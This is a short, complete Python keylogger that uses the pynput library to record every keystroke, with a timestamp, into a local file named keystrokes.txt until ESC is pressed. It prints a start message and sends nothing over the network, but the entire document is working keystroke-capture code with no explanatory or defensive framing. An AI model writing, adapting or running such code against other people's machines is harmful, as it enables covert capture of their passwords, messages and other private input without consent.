from pynput import keyboard
from datetime import datetime

LOG_FILE = "keystrokes.txt"


def write_log(key):
    time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    try:
        k = key.char
    except AttributeError:
        k = str(key)

    with open(LOG_FILE, "a") as f:
        f.write(f"{time} : {k}\n")


def on_press(key):
    write_log(key)


def on_release(key):
    if key == keyboard.Key.esc:
        print("Logging stopped.")
        return False


print("[*] Keylogger started (Press ESC to stop)")

with keyboard.Listener(on_press=on_press,
                       on_release=on_release) as listener:
    listener.join()


